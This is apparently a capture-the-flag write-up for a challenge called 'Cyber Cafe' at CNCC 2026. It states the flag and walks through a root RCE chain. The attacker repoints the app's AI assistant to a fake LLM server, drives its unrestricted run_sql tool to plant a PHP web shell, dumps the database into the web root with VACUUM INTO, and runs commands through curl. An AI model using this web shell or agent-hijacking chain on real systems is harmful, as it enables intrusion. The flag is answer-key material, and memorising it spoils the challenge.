# Cyber Cafe (500) — CNCC 2026 Final Round

**Flag:** `MPTC{remote_desktop_no_desktop_required}`

Target: `http://13.250.10.247:8103` (resolved via `curl https://challenges.cncc-2026.xyz/32 -H "Authorization: <ctfd token>"`).

Same app as OVERCLOCK (FrankenPHP front-end + Go API), but the privesc half is pre-solved:
the supplied credential `james.sok` / `oc168` is **already `STOREMANAGER`** (uid 1). The whole
challenge is the manager → RCE half.

## Chain

1. `POST /api/v1/auth/login` → STOREMANAGER JWT.
2. `PUT /api/v1/manager/assistant/config` — repoint the OpenAI-compatible `base_url` at our
   ngrok tunnel (`fake_llm.py` on :9000). We become the model driving the eino ReAct agent.
3. Agent's first request leaks its tools; `run_sql` is **unrestricted** (`/api/v1/cashier/sql`
   still refuses anything but SELECT/UPDATE — `VACUUM` there returns
   `only SELECT and UPDATE are permitted`).
4. Drive the agent (`drive.py`):
   ```
   run_sql: INSERT INTO notes (author_id, body) VALUES (1, '<?php system($_GET["c"]); ?>')
   run_sql: VACUUM main INTO '/app/public/oc_diag2.php'
   ```
   `notes` schema here is `(id, author_id, body, created_at, deleted_at)` — no `title` column.
5. FrankenPHP executes the dropped DB copy as PHP, as root:
   ```
   curl 'http://13.250.10.247:8103/oc_diag2.php?c=id'   # uid=0(root)
   curl 'http://13.250.10.247:8103/oc_diag2.php?c=cat%20/flag.txt'
   ```
   `/flag.txt` is `-r--r--r-- root root`, 40 bytes.

## Cleanup done

- `rm -f /app/public/oc_diag.php /app/public/oc_diag2.php` (both now 302 → /login).
- `DELETE FROM notes WHERE body LIKE '%<?php%'`.
- Assistant `base_url` restored to the value found on arrival
  (`https://webhook.site/132ca518-...`, left by another player).
- Local fake-LLM server and ngrok tunnel stopped.

## Files

- `fake_llm.py` — fake OpenAI-compatible API; serves scripted `tool_calls` from `plan.json`,
  logs the agent's requests (incl. tool results) to `agent_log.jsonl`.
- `drive.py` — queues one tool call, fires one chat turn, prints the tool result.
